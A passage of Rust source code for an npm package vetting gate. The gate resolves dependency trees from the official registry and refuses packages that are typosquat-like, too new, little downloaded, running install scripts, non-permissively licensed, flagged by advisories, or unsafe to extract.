//! Vetted package gate: the builder asks for an npm package, this server checks
//! it against registry.npmjs.org and only an approved package enters the
//! content-addressed cache and the project's pinned lockfile. The build sandbox
//! installs nothing and has no network: it links approved packages from the
//! cache only.
//!
//! Rules for every package in the tree (direct and transitive):
//! - not on the deny list, valid npm name, not a typo of a popular package
//! - published at least 30 days ago and at least the configured weekly downloads
//! - no lifecycle install scripts (preinstall, install, postinstall, prepare)
//! - a known permissive licence (MIT, ISC, BSD-2-Clause, BSD-3-Clause, Apache-2.0, MPL-2.0)
//! - no high or critical advisory from the npm advisory bulk API
//! - tarball sha512 matches the registry integrity, size caps hold
//!
//! Hosted storage is described by the `PackageCache` trait: `LocalCache` is
//! implemented now; `HostedS3Cache` documents the S3 layout and mount for the
//! hosted sandbox (see docs/sandbox.md).
use crate::connectors;
use base64::Engine as _;
use flate2::read::GzDecoder;
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};
use sha2::{Digest, Sha512};
use std::{
    collections::{BTreeMap, BTreeSet},
    future::Future,
    path::{Path, PathBuf},
    pin::Pin,
    time::Duration,
};

pub const REGISTRY: &str = "https://registry.npmjs.org";
pub const DOWNLOADS_API: &str = "https://api.npmjs.org";
const MAX_NAME: usize = 214;
const FETCH_TIMEOUT: Duration = Duration::from_secs(20);
const MAX_PACKUMENT: usize = 16 * 1024 * 1024;
const MAX_ADVISORIES: usize = 4 * 1024 * 1024;
const MAX_DOWNLOADS: usize = 256 * 1024;

/// Permissive and open licences the gate accepts (SPDX identifiers).
pub const ALLOWED_LICENSES: [&str; 8] = [
    "MIT",
    "ISC",
    "BSD-2-Clause",
    "BSD-3-Clause",
    "Apache-2.0",
    "MPL-2.0",
    "0BSD",
    "Unlicense",
];

/// Names an attacker imitates with a one-character change. A young package one
/// edit away from one of these is refused as typosquat-like even when its
/// download count would otherwise be enough.
const POPULAR: &[&str] = &[
    "react", "react-dom", "lodash", "axios", "express", "typescript", "vite", "vue", "next",
    "moment", "dayjs", "date-fns", "three", "d3", "recharts", "chart.js", "chalk", "commander",
    "request", "debug", "dotenv", "eslint", "prettier", "webpack", "zod", "uuid", "classnames",
    "tailwindcss", "framer-motion", "redux", "zustand", "jest", "vitest", "ts-node", "nodemon",
    "cors", "body-parser", "mongoose", "socket.io", "ws", "cheerio", "jquery", "bootstrap",
    "underscore", "ramda", "rxjs", "immer", "formik", "yup", "react-router", "react-router-dom",
    "styled-components", "postcss", "autoprefixer", "rollup", "esbuild", "tsup", "glob", "minimist",
    "semver", "yargs", "inquirer", "ora", "rimraf", "mkdirp", "nanoid", "clsx", "lucide-react",
    "sonner",
];

#[derive(Clone, Debug)]
pub struct GateConfig {
    pub registry: String,
    pub downloads_api: String,
    pub min_age_days: i64,
    pub min_weekly_downloads: u64,
    pub deny: Vec<String>,
    /// True only for a local fake registry in tests: allows http and loopback.
    pub allow_private_registry: bool,
    pub max_tarball_bytes: usize,
    pub max_package_bytes: usize,
    pub max_project_bytes: u64,
    pub max_packages: usize,
    pub max_depth: usize,
}

impl Default for GateConfig {
    fn default() -> Self {
        Self {
            registry: REGISTRY.into(),
            downloads_api: DOWNLOADS_API.into(),
            min_age_days: 30,
            min_weekly_downloads: 1_000,
            deny: Vec::new(),
            allow_private_registry: false,
            max_tarball_bytes: 15 * 1024 * 1024,
            max_package_bytes: 80 * 1024 * 1024,
            max_project_bytes: 200 * 1024 * 1024,
            max_packages: 80,
            max_depth: 12,
        }
    }
}

impl GateConfig {
    pub fn configured() -> Self {
        let env_num = |key: &str| std::env::var(key).ok().and_then(|v| v.trim().parse::<u64>().ok());
        let mut config = Self::default();
        if let Some(n) = env_num("UNTL_PACKAGE_MIN_AGE_DAYS") {
            config.min_age_days = n as i64;
        }
        if let Some(n) = env_num("UNTL_PACKAGE_MIN_DOWNLOADS") {
            config.min_weekly_downloads = n;
        }
        if let Ok(text) = std::env::var("UNTL_PACKAGE_DENY") {
            config.deny = text
                .split(',')
                .map(|s| s.trim().to_lowercase())
                .filter(|s| !s.is_empty())
                .collect();
        }
        if let Some(n) = env_num("UNTL_PACKAGE_MAX_BYTES") {
            config.max_package_bytes = n as usize;
        }
        if let Some(n) = env_num("UNTL_PACKAGE_MAX_PROJECT_BYTES") {
            config.max_project_bytes = n;
        }
        config
    }
}

/// One pinned package in the project lockfile. `key` is the sha512 hex of the
/// tarball, which is also its folder name in the content-addressed cache.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Locked {
    pub version: String,
    pub integrity: String,
    pub key: String,
    pub license: String,
    #[serde(default)]
    pub direct: bool,
    #[serde(default)]
    pub bytes: u64,
}

#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Lockfile {
    #[serde(default)]
    pub packages: BTreeMap<String, Locked>,
}

impl Lockfile {
    pub fn from_value(value: &Value) -> Self {
        serde_json::from_value(value.clone()).unwrap_or_default()
    }
    pub fn to_value(&self) -> Value {
        if self.packages.is_empty() {
            Value::Null
        } else {
            serde_json::to_value(self).unwrap_or(Value::Null)
        }
    }
    /// The packages the sandbox links from the cache: name, version and key.
    pub fn sandbox_packages(&self) -> Value {
        Value::Array(
            self.packages
                .iter()
                .map(|(name, p)| json!({"name": name, "version": p.version, "key": p.key}))
                .collect(),
        )
    }
    pub fn total_bytes(&self) -> u64 {
        self.packages.values().map(|p| p.bytes).sum()
    }
    pub fn names(&self) -> Vec<String> {
        self.packages
            .iter()
            .map(|(name, p)| format!("{name}@{}", p.version))
            .collect()
    }
}

/// What the gate added. `summary` is the one line the build steps show:
/// `dayjs@1.11.13 (checked: age, downloads, no install scripts, advisories clean, MIT)`.
#[allow(dead_code)]
#[derive(Clone, Debug)]
pub struct Added {
    pub name: String,
    pub version: String,
    pub license: String,
    pub summary: String,
    /// Names newly pinned by this call (the package and any new dependencies).
    pub pinned: Vec<String>,
    pub already: bool,
}

/// A refusal in one line, with an alternative already in the kit when one fits.
#[derive(Clone, Debug)]
pub struct Refusal(pub String);

impl std::fmt::Display for Refusal {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

type BoxFut<'a, T> = Pin<Box<dyn Future<Output = Result<T, String>> + Send + 'a>>;

/// The npm endpoints the gate reads. Production uses `NpmRegistry` only
/// (registry.npmjs.org and api.npmjs.org, resolved, checked and pinned).
pub trait Registry: Send + Sync {
    fn packument<'a>(&'a self, name: &'a str) -> BoxFut<'a, Value>;
    fn weekly_downloads<'a>(&'a self, name: &'a str) -> BoxFut<'a, u64>;
    fn tarball<'a>(&'a self, url: &'a str) -> BoxFut<'a, Vec<u8>>;
    fn advisories<'a>(&'a self, body: &'a Value) -> BoxFut<'a, Value>;
}

/// The real npm registry, pinned to its own two hosts. No other host is ever
/// contacted: metadata and advisories from registry.npmjs.org, weekly download
/// counts from api.npmjs.org (npm's official download API).
pub struct NpmRegistry {
    pub registry: String,
    pub downloads_api: String,
    pub allow_private: bool,
}

impl NpmRegistry {
    pub fn new(config: &GateConfig) -> Self {
        Self {
            registry: config.registry.trim_end_matches('/').to_string(),
            downloads_api: config.downloads_api.trim_end_matches('/').to_string(),
            allow_private: config.allow_private_registry,
        }
    }

    async fn request(&self, base: &str, method: reqwest::Method, path: &str, body: Option<&Value>, max: usize) -> Result<Vec<u8>, String> {
        let base_url = reqwest::Url::parse(base).map_err(|_| "The package registry address could not be read.".to_string())?;
        if base_url.scheme() != "https" && !self.allow_private {
            return Err("The package registry must be reached over https.".into());
        }
        let host = base_url.host_str().ok_or("The package registry address has no host.")?.to_string();
        let port = base_url.port_or_known_default().unwrap_or(443);
        let addr = connectors::checked_addr("package registry", host.trim_matches(['[', ']']), port, self.allow_private)
            .await
            .map_err(|e| e.message())?;
        let url = format!("{base}{path}");
        let client = reqwest::Client::builder()
            .timeout(FETCH_TIMEOUT)
            .redirect(reqwest::redirect::Policy::none())
            .user_agent("untl-package-gate")
            .no_proxy()
            .resolve(&host, addr)
            .build()
            .map_err(|_| "The package registry could not be reached.".to_string())?;
        let mut request = client.request(method, url).header("accept", "application/json");
        if let Some(body) = body {
            request = request.json(body);
        }
        let response = request.send().await.map_err(|_| "The package registry did not answer.".to_string())?;
        if response.status().is_redirection() {
            return Err("The package registry answered with a redirect, which the gate refuses.".into());
        }
        connectors::read_capped(response, max)
            .await
            .ok_or_else(|| "The package registry refused or sent an unreadable answer.".to_string())
    }
}

fn encoded_name(name: &str) -> String {
    // Scoped names keep their slash: npm serves /@scope/name and /@scope%2fname.
    let mut out = String::new();
    for c in name.chars() {
        if c.is_ascii_alphanumeric() || matches!(c, '@' | '/' | '-' | '_' | '.' | '~') {
            out.push(c);
        } else {
            out.push_str(&format!("%{:02X}", c as u32));
        }
    }
    out
}

impl Registry for NpmRegistry {
    fn packument<'a>(&'a self, name: &'a str) -> BoxFut<'a, Value> {
        Box::pin(async move {
            let bytes = self
                .request(&self.registry, reqwest::Method::GET, &format!("/{}", encoded_name(name)), None, MAX_PACKUMENT)
                .await?;
            serde_json::from_slice(&bytes).map_err(|_| "The package registry sent unreadable metadata.".to_string())
        })
    }
    fn weekly_downloads<'a>(&'a self, name: &'a str) -> BoxFut<'a, u64> {
        Box::pin(async move {
            let bytes = self
                .request(
                    &self.downloads_api,
                    reqwest::Method::GET,
                    &format!("/downloads/point/last-week/{}", encoded_name(name)),
                    None,
                    MAX_DOWNLOADS,
                )
                .await?;
            let value: Value = serde_json::from_slice(&bytes).map_err(|_| "The download count could not be read.".to_string())?;
            value["downloads"]
                .as_u64()
                .ok_or_else(|| "The package has no weekly download count.".to_string())
        })
    }
    fn tarball<'a>(&'a self, url: &'a str) -> BoxFut<'a, Vec<u8>> {
        Box::pin(async move {
            let parsed = reqwest::Url::parse(url).map_err(|_| "The package tarball address could not be read.".to_string())?;
            let allowed_base = reqwest::Url::parse(&self.registry).ok();
            let same_origin = allowed_base.as_ref().is_some_and(|base| {
                parsed.scheme() == base.scheme() && parsed.host_str() == base.host_str() && parsed.port_or_known_default() == base.port_or_known_default()
            });
            if !same_origin {
                return Err("The package tarball is not on the package registry, so the gate refuses it.".into());
            }
            let path = parsed.path().to_string();
            self.request(&self.registry, reqwest::Method::GET, &path, None, 15 * 1024 * 1024).await
        })
    }
    fn advisories<'a>(&'a self, body: &'a Value) -> BoxFut<'a, Value> {
        Box::pin(async move {
            let bytes = self
                .request(
                    &self.registry,
                    reqwest::Method::POST,
                    "/-/npm/v1/security/advisories/bulk",
                    Some(body),
                    MAX_ADVISORIES,
                )
                .await?;
            serde_json::from_slice(&bytes).map_err(|_| "The advisory answer could not be read.".to_string())
        })
    }
}

/// Where approved packages live. Local servers use a folder on disk. The
/// hosted service mounts the same content-addressed layout read-only into the
/// sandbox image (see `HostedS3Cache` and docs/sandbox.md).
pub trait PackageCache: Send + Sync {
    /// Store the tarball and its extracted folder under the content key, and
    /// return the folder holding the extracted package.
    fn store(&self, key: &str, tarball: &[u8], extracted: &Path) -> Result<PathBuf, String>;
    /// The extracted folder for `key`, when it is cached.
    fn dir(&self, key: &str) -> Option<PathBuf>;
}

#[derive(Clone, Debug)]
pub struct LocalCache {
    pub root: PathBuf,
}

impl LocalCache {
    pub fn configured() -> Self {
        Self::new(
            std::env::var_os("UNTL_PACKAGE_CACHE")
                .map(PathBuf::from)
                .unwrap_or_else(|| PathBuf::from(".untl/packages")),
        )
    }
    pub fn new(root: impl Into<PathBuf>) -> Self {
        Self { root: root.into() }
    }
    pub fn tarball_path(&self, key: &str) -> PathBuf {
        self.root.join("tarballs").join(format!("{key}.tgz"))
    }
    pub fn package_path(&self, key: &str) -> PathBuf {
        self.root.join("packages").join(key)
    }
}

impl PackageCache for LocalCache {
    fn store(&self, key: &str, tarball: &[u8], extracted: &Path) -> Result<PathBuf, String> {
        let target = self.package_path(key);
        if target.is_dir() {
            return Ok(target);
        }
        let tarballs = self.root.join("tarballs");
        let _ = self.tarball_path(key);
        std::fs::create_dir_all(&tarballs).map_err(|_| "The package cache folder could not be made.".to_string())?;
        std::fs::create_dir_all(self.root.join("packages")).map_err(|_| "The package cache folder could not be made.".to_string())?;
        // Write the tarball first (atomic rename), then the extracted folder.
        let tmp_tarball = tarballs.join(format!(".tmp-{key}-{}.tgz", crate::model::token()));
        std::fs::write(&tmp_tarball, tarball).map_err(|_| "The package could not be stored in the cache.".to_string())?;
        std::fs::rename(&tmp_tarball, tarballs.join(format!("{key}.tgz")))
            .map_err(|_| "The package could not be stored in the cache.".to_string())?;
        let staging = self.root.join(format!(".staging-{key}-{}", crate::model::token()));
        copy_dir(extracted, &staging)?;
        match std::fs::rename(&staging, &target) {
            Ok(()) => Ok(target),
            Err(_) if target.is_dir() => {
                let _ = std::fs::remove_dir_all(&staging);
                Ok(target)
            }
            Err(_) => {
                let _ = std::fs::remove_dir_all(&staging);
                Err("The package could not be stored in the cache.".into())
            }
        }
    }
    fn dir(&self, key: &str) -> Option<PathBuf> {
        let path = self.package_path(key);
        path.is_dir().then_some(path)
    }
}

fn copy_dir(from: &Path, to: &Path) -> Result<(), String> {
    std::fs::create_dir_all(to).map_err(|_| "The package cache folder could not be made.".to_string())?;
    let entries = std::fs::read_dir(from).map_err(|_| "The package cache folder could not be read.".to_string())?;
    for entry in entries {
        let entry = entry.map_err(|_| "The package cache folder could not be read.".to_string())?;
        let target = to.join(entry.file_name());
        let kind = entry.file_type().map_err(|_| "The package cache folder could not be read.".to_string())?;
        if kind.is_dir() {
            copy_dir(&entry.path(), &target)?;
        } else if kind.is_file() {
            std::fs::copy(entry.path(), &target).map_err(|_| "The package could not be stored in the cache.".to_string())?;
        }
    }
    Ok(())
}

/// The hosted package cache layout, documented for the sandbox image.
///
/// S3 (same account as the sandbox Lambda):
///   s3://<bucket>/packages/sha512/<key>.tgz      the verified tarball
///   s3://<bucket>/packages/sha512/<key>/...      the unpacked package (package.json at the root)
///
/// The sandbox image fetches each request's `packages` keys into a read-only
/// folder mounted at `/opt/untl/packages` with the same layout:
///   /opt/untl/packages/sha512/<key>/package.json
/// and `UNTL_PACKAGE_CACHE=/opt/untl/packages/sha512`. This adapter is not
/// wired on this server yet; it fails closed with a clear message.
#[derive(Clone, Debug)]
pub struct HostedS3Cache {
    pub bucket: String,
    pub prefix: String,
}

#[allow(dead_code)]
impl HostedS3Cache {
    pub fn configured() -> Option<Self> {
        let bucket = std::env::var("UNTL_PACKAGE_BUCKET").ok().filter(|b| !b.trim().is_empty())?;
        Some(Self {
            bucket: bucket.trim().to_string(),
            prefix: "packages".into(),
        })
    }
    pub fn tarball_key(&self, key: &str) -> String {
        format!("{}/sha512/{key}.tgz", self.prefix)
    }
    pub fn package_prefix(&self, key: &str) -> String {
        format!("{}/sha512/{key}/", self.prefix)
    }
    pub const MOUNT: &'static str = "/opt/untl/packages/sha512";
}

impl PackageCache for HostedS3Cache {
    fn store(&self, _key: &str, _tarball: &[u8], _extracted: &Path) -> Result<PathBuf, String> {
        Err(format!(
            "The hosted package cache (s3://{}/{}) is not wired on this server yet. Use a local package cache (UNTL_PACKAGE_CACHE).",
            self.bucket, self.prefix
        ))
    }
    fn dir(&self, _key: &str) -> Option<PathBuf> {
        None
    }
}

/// The gate: config, registry and cache.
#[derive(Clone)]
pub struct Gate {
    pub config: GateConfig,
    pub registry: std::sync::Arc<dyn Registry>,
    pub cache: std::sync::Arc<dyn PackageCache>,
}

impl Gate {
    pub fn new(config: GateConfig, registry: std::sync::Arc<dyn Registry>, cache: std::sync::Arc<dyn PackageCache>) -> Self {
        Self { config, registry, cache }
    }

    pub fn configured() -> Self {
        #[cfg(test)]
        if let Some(gate) = TEST_GATE.lock().unwrap().clone() {
            return gate;
        }
        let config = GateConfig::configured();
        let registry = std::sync::Arc::new(NpmRegistry::new(&config));
        let cache: std::sync::Arc<dyn PackageCache> = match HostedS3Cache::configured() {
            Some(s3) => std::sync::Arc::new(s3),
            None => std::sync::Arc::new(LocalCache::configured()),
        };
        Self::new(config, registry, cache)
    }

    /// Check and pin one package (and its transitive dependencies) into
    /// `lockfile`. Nothing changes in the lockfile or the cache when any rule
    /// refuses.
    pub async fn add(&self, lockfile: &mut Lockfile, name: &str, version: Option<&str>, _reason: &str) -> Result<Added, Refusal> {
        let name = name.trim().to_lowercase();
        if !valid_name(&name) {
            return Err(Refusal(format!(
                "{name:?} is not a valid npm package name. {}",
                suggest(&name)
            )));
        }
        let want = version.map(|v| v.trim()).filter(|v| !v.is_empty());
        if let Some(existing) = lockfile.packages.get(&name) {
            let same = match want {
                Some(v) if v != "latest" => existing.version == v,
                _ => true,
            };
            if same && existing.direct {
                let summary = format!(
                    "{name}@{} (checked: age, downloads, no install scripts, advisories clean, {})",
                    existing.version, existing.license
                );
                return Ok(Added {
                    name: name.clone(),
                    version: existing.version.clone(),
                    license: existing.license.clone(),
                    summary,
                    pinned: Vec::new(),
                    already: true,
                });
            }
        }
        if lockfile.packages.len() >= self.config.max_packages {
            return Err(Refusal(format!(
                "This project already has {} packages, the limit. {}",
                self.config.max_packages,
                suggest(&name)
            )));
        }

        // 1. Resolve the tree: one version per package name, transitive deps included.
        let resolved = self.resolve(&name, want).await?;
        let fresh: Vec<String> = resolved
            .iter()
            .filter(|(n, r)| lockfile.packages.get(*n).is_none_or(|p| p.version != r.version))
            .map(|(n, _)| n.clone())
            .collect();
        if fresh.is_empty() {
            // Everything is already pinned in this project at these versions.
            let root = &resolved[&name];
            let existing = &lockfile.packages[&name];
            let summary = format!(
                "{name}@{} (checked: age, downloads, no install scripts, advisories clean, {})",
                root.version, existing.license
            );
            return Ok(Added {
                name: name.clone(),
                version: root.version.clone(),
                license: existing.license.clone(),
                summary,
                pinned: Vec::new(),
                already: true,
            });
        }

        // 2. Rule checks on every fresh package.
        let now = chrono::Utc::now().timestamp();
        let min_age_secs = self.config.min_age_days * 86_400;
        for (pkg, r) in &resolved {
            if fresh.contains(pkg) {
                let downloads = self.downloads(pkg).await?;
                check_typosquat(pkg, downloads, self.config.min_weekly_downloads)?;
                if downloads < self.config.min_weekly_downloads {
                    return Err(Refusal(format!(
                        "{pkg} has only {downloads} weekly downloads; the gate requires at least {}. {}",
                        self.config.min_weekly_downloads,
                        suggest(pkg)
                    )));
                }
                self.check_metadata(pkg, r, now - min_age_secs)?;
            }
        }
        // 3. Advisories for every resolved package in one bulk call.
        let mut bulk = Map::new();
        for (pkg, r) in &resolved {
            bulk.insert(pkg.clone(), json!([r.version]));
        }
        let advisories = self
            .registry
            .advisories(&Value::Object(bulk))
            .await
            .map_err(|e| Refusal(format!("The advisory check could not run: {e}")))?;
        if !advisories.is_object() {
            return Err(Refusal("The advisory check sent an answer the gate could not read, so nothing was added.".into()));
        }
        for (pkg, r) in &resolved {
            check_advisories(pkg, &r.version, &advisories)?;
        }
        // 4. Tarball: size, sha512 integrity, safe extraction, cache.
        let mut new_entries: Vec<(String, Locked)> = Vec::new();
        let mut total_new: u64 = 0;
        for pkg in &fresh {
            let r = &resolved[pkg];
            let bytes = self
                .registry
                .tarball(&r.tarball)
                .await
                .map_err(|e| Refusal(format!("{pkg}@{} could not be fetched: {e}. {}", r.version, suggest(pkg))))?;
            if bytes.len() > self.config.max_tarball_bytes {
                return Err(Refusal(format!(
                    "{pkg}@{} is {} MB, over the {} MB package limit. {}",
                    r.version,
                    bytes.len() / (1024 * 1024),
                    self.config.max_tarball_bytes / (1024 * 1024),
                    suggest(pkg)
                )));
            }
            let key = verify_integrity(pkg, &r.version, &bytes, &r.integrity)?;
            let dir = self.cache.dir(&key);
            let size = if dir.is_some() {
                r.unpacked
            } else {
                let (extracted, size) = self.extract(pkg, &r.version, &bytes)?;
                if size > self.config.max_package_bytes as u64 {
                    let _ = std::fs::remove_dir_all(&extracted);
                    return Err(Refusal(format!(
                        "{pkg}@{} unpacks to {} MB, over the {} MB package limit. {}",
                        r.version,
                        size / (1024 * 1024),
                        self.config.max_package_bytes / (1024 * 1024),
                        suggest(pkg)
                    )));
                }
                self.cache
                    .store(&key, &bytes, &extracted)
                    .map_err(|e| Refusal(format!("{pkg}@{} could not be stored in the package cache: {e}", r.version)))?;
                let _ = std::fs::remove_dir_all(&extracted);
                size
            };
            total_new += size;
            new_entries.push((
                pkg.clone(),
                Locked {
                    version: r.version.clone(),
                    integrity: r.integrity.clone(),
                    key,
                    license: r.license.clone(),
                    direct: *pkg == name,
                    bytes: size,
                },
            ));
        }
        let project_total = lockfile.total_bytes() + total_new;
        if project_total > self.config.max_project_bytes {
            return Err(Refusal(format!(
                "This project's packages would take {} MB, over the {} MB project limit. {}",
                project_total / (1024 * 1024),
                self.config.max_project_bytes / (1024 * 1024),
                suggest(&name)
            )));
        }
        for (pkg, locked) in new_entries {
            lockfile.packages.insert(pkg, locked);
        }
        let root = &lockfile.packages[&name];
        let summary = format!(
            "{name}@{} (checked: age, downloads, no install scripts, advisories clean, {})",
            root.version, root.license
        );
        Ok(Added {
            name,
            version: root.version.clone(),
            license: root.license.clone(),
            summary,
            pinned: fresh,
            already: false,
        })
    }

    async fn resolve(&self, root: &str, version: Option<&str>) -> Result<BTreeMap<String, Resolved>, Refusal> {
        let mut packuments: BTreeMap<String, Value> = BTreeMap::new();
        let mut roots: BTreeMap<String, String> = BTreeMap::new();
        {
            let doc = self.fetch_packument(root, &mut packuments).await?;
            let chosen = match version {
                Some(v) if v != "latest" => {
                    if doc["versions"].get(v).is_none() {
                        return Err(Refusal(format!(
                            "{root} has no version {v}. {}",
                            suggest(root)
                        )));
                    }
                    v.to_string()
                }
                _ => doc["dist-tags"]["latest"]
                    .as_str()
                    .ok_or_else(|| Refusal(format!("{root} has no latest version. {}", suggest(root))))?
                    .to_string(),
            };
            roots.insert(root.to_string(), chosen);
        }
        // Fixed point: each package name gets one version satisfying every
        // range asked of it. Re-resolve when a later range disagrees.
        let mut ranges: BTreeMap<String, Vec<String>> = roots.iter().map(|(n, v)| (n.clone(), vec![format!("={v}")])).collect();
        let mut chosen: BTreeMap<String, String> = roots.clone();
        let mut depths: BTreeMap<String, usize> = roots.keys().map(|n| (n.clone(), 0)).collect();
        for _round in 0..40 {
            let mut changed = false;
            let mut queue: Vec<String> = chosen.keys().cloned().collect();
            queue.sort();
            let mut seen: BTreeSet<String> = BTreeSet::new();
            while let Some(pkg) = queue.pop() {
                if !seen.insert(pkg.clone()) {
                    continue;
                }
                let doc = self.fetch_packument(&pkg, &mut packuments).await?.clone();
                let ver = chosen[&pkg].clone();
                let Some(meta) = doc["versions"].get(&ver) else {
                    return Err(Refusal(format!("{pkg}@{ver} is not in the registry metadata.")));
                };
                let Some(deps) = meta["dependencies"].as_object() else { continue };
                for (dep, range) in deps {
                    if !dependency_name_ok(dep) {
                        return Err(Refusal(format!(
                            "{pkg}@{ver} depends on {dep:?}, which is not a valid npm package name, so the gate refuses it. {}",
                            suggest(root)
                        )));
                    }
                    let range = range.as_str().unwrap_or("*");
                    let depth = depths.get(&pkg).copied().unwrap_or(0) + 1;
                    if depth > self.config.max_depth {
                        return Err(Refusal(format!(
                            "{root}'s dependency tree is deeper than {} packages. {}",
                            self.config.max_depth,
                            suggest(root)
                        )));
                    }
                    depths.entry(dep.clone()).or_insert(depth);
                    let entry = ranges.entry(dep.clone()).or_default();
                    if !entry.iter().any(|r| r == range) {
                        entry.push(range.to_string());
                        changed = true;
                    }
                    let current = chosen.get(dep).cloned();
                    let ok = current.as_ref().is_some_and(|v| entry.iter().all(|r| satisfies(v, r)));
                    if !ok {
                        let all_ranges = entry.clone();
                        let dep_doc = self.fetch_packument(dep, &mut packuments).await?;
                        let picked = pick_version(&doc_versions(&dep_doc), &all_ranges).ok_or_else(|| {
                            Refusal(format!(
                                "{dep} has no version that satisfies {}. {}",
                                all_ranges.join(" and "),
                                suggest(dep)
                            ))
                        })?;
                        if current.as_deref() != Some(picked.as_str()) {
                            chosen.insert(dep.clone(), picked);
                            changed = true;
                        }
                    }
                    if !queue.contains(dep) {
                        queue.push(dep.clone());
                    }
                }
                if chosen.len() > self.config.max_packages {
                    return Err(Refusal(format!(
                        "The dependency tree has more than {} packages. {}",
                        self.config.max_packages,
                        suggest(root)
                    )));
                }
            }
            if !changed {
                break;
            }
        }
        // Every chosen version must satisfy every range asked of it.
        for (pkg, ranges) in &ranges {
            let v = chosen.get(pkg).ok_or_else(|| Refusal(format!("Could not resolve {pkg}.")))?;
            if !ranges.iter().all(|r| satisfies(v, r)) {
                return Err(Refusal(format!(
                    "{pkg} needs two incompatible versions ({}). {}",
                    ranges.join(" and "),
                    suggest(root)
                )));
            }
        }
        let mut out = BTreeMap::new();
        for (pkg, ver) in &chosen {
            let doc = self.fetch_packument(pkg, &mut packuments).await?.clone();
            let meta = doc["versions"].get(ver).ok_or_else(|| Refusal(format!("{pkg}@{ver} is not in the registry metadata.")))?;
            let dist = &meta["dist"];
            let integrity = dist["integrity"]
                .as_str()
                .and_then(|i| i.split_whitespace().find(|part| part.starts_with("sha512-")))
                .ok_or_else(|| Refusal(format!("{pkg}@{ver} has no sha512 integrity in the registry metadata, so the gate refuses it.")))?
                .to_string();
            let tarball = dist["tarball"]
                .as_str()
                .ok_or_else(|| Refusal(format!("{pkg}@{ver} has no tarball address in the registry metadata.")))?
                .to_string();
            let published = doc["time"].get(ver).and_then(Value::as_str).unwrap_or_default().to_string();
            let license = license_of(meta).ok_or_else(|| Refusal(format!("{pkg}@{ver} has no licence in the registry metadata. {}", suggest(pkg))))?;
            let scripts: Vec<String> = meta["scripts"]
                .as_object()
                .map(|s| {
                    ["preinstall", "install", "postinstall", "prepare"]
                        .iter()
                        .filter(|k| s.get(**k).and_then(Value::as_str).is_some_and(|v| !v.trim().is_empty()))
                        .map(|k| (*k).to_string())
                        .collect()
                })
                .unwrap_or_default();
            let has_install_script = meta["hasInstallScript"].as_bool() == Some(true) || !scripts.is_empty();
            out.insert(
                pkg.clone(),
                Resolved {
                    version: ver.clone(),
                    tarball,
                    integrity,
                    license,
                    published,
                    scripts,
                    has_install_script,
                    unpacked: dist["unpackedSize"].as_u64().unwrap_or(0),
                },
            );
        }
        Ok(out)
    }

    async fn fetch_packument(&self, name: &str, cache: &mut BTreeMap<String, Value>) -> Result<Value, Refusal> {
        if let Some(doc) = cache.get(name) {
            return Ok(doc.clone());
        }
        let doc = self
            .registry
            .packument(name)
            .await
            .map_err(|e| Refusal(format!("{name} could not be read from the registry: {e}. {}", suggest(name))))?;
        cache.insert(name.to_string(), doc.clone());
        Ok(doc)
    }

    fn check_metadata(&self, pkg: &str, r: &Resolved, oldest_allowed: i64) -> Result<(), Refusal> {
        if self.config.deny.iter().any(|d| d == pkg) {
            return Err(Refusal(format!("{pkg} is on this server's package deny list. {}", suggest(pkg))));
        }
        if r.has_install_script {
            let which = if r.scripts.is_empty() { "an install script".to_string() } else { format!("install scripts ({})", r.scripts.join(", ")) };
            return Err(Refusal(format!(
                "{pkg}@{} runs {which}, and the gate refuses packages that run code at install time. {}",
                r.version,
                suggest(pkg)
            )));
        }
        if !license_allowed(&r.license) {
            return Err(Refusal(format!(
                "{pkg}@{} is licensed {}, which is not on the gate's permissive licence list. {}",
                r.version,
                r.license,
                suggest(pkg)
            )));
        }
        let published = chrono::DateTime::parse_from_rfc3339(&r.published)
            .map(|t| t.timestamp())
            .map_err(|_| Refusal(format!("{pkg}@{} has no publish date in the registry metadata, so the gate cannot check its age.", r.version)))?;
        if published > oldest_allowed {
            let days = (chrono::Utc::now().timestamp() - published).max(0) / 86_400;
            return Err(Refusal(format!(
                "{pkg}@{} is only {days} days old; a package must be at least {} days old. {}",
                r.version,
                self.config.min_age_days,
                suggest(pkg)
            )));
        }
        Ok(())
    }

    async fn downloads(&self, pkg: &str) -> Result<u64, Refusal> {
        self.registry
            .weekly_downloads(pkg)
            .await
            .map_err(|e| Refusal(format!("{pkg}'s weekly download count could not be read: {e}")))
    }

    fn extract(&self, pkg: &str, version: &str, bytes: &[u8]) -> Result<(PathBuf, u64), Refusal> {
        let decoder = GzDecoder::new(std::io::Cursor::new(bytes));
        let mut archive = tar::Archive::new(decoder);
        let entries = archive
            .entries()
            .map_err(|_| Refusal(format!("{pkg}@{version} has a tarball the gate could not read.")))?;
        let root = std::env::temp_dir().join(format!("untl-pkg-{}-{}", crate::model::token(), std::process::id()));
        std::fs::create_dir_all(&root).map_err(|_| Refusal("The package cache folder could not be made.".into()))?;
        let mut total: u64 = 0;
        let mut count = 0usize;
        let result = (|| -> Result<(), Refusal> {
            for entry in entries {
                let mut entry = entry.map_err(|_| Refusal(format!("{pkg}@{version} has a tarball the gate could not read.")))?;
                let kind = entry.header().entry_type();
                if kind.is_dir() {
                    continue;
                }
                if !kind.is_file() {
                    return Err(Refusal(format!(
                        "{pkg}@{version} contains a link or special file, which the gate refuses."
                    )));
                }
                let path = entry.path().map_err(|_| Refusal(format!("{pkg}@{version} has an unreadable file name.")))?.to_string_lossy().into_owned();
                let Some(rel) = path.strip_prefix("package/") else {
                    return Err(Refusal(format!(
                        "{pkg}@{version} has a file outside the package folder ({path}), which the gate refuses."
                    )));
                };
                if rel.is_empty()
                    || rel.starts_with('/')
                    || rel.contains('\\')
                    || rel.split('/').any(|p| p.is_empty() || p == "." || p == "..")
                {
                    return Err(Refusal(format!("{pkg}@{version} has an unsafe path ({path}), which the gate refuses.")));
                }
                count += 1;
                if count > 20_000 {
                    return Err(Refusal(format!("{pkg}@{version} has more than 20,000 files, over the package limit.")));
                }
                // Files a dependency bundles inside its own tarball never went
                // through the gate (licence, advisories, age), so they are refused.
                if rel.split('/').any(|p| p == "node_modules") {
                    return Err(Refusal(format!(
                        "{pkg}@{version} bundles other packages inside its tarball ({path}), which the gate cannot check. {}",
                        suggest(pkg)
                    )));
                }
                let target = root.join(rel);
                if let Some(parent) = target.parent() {
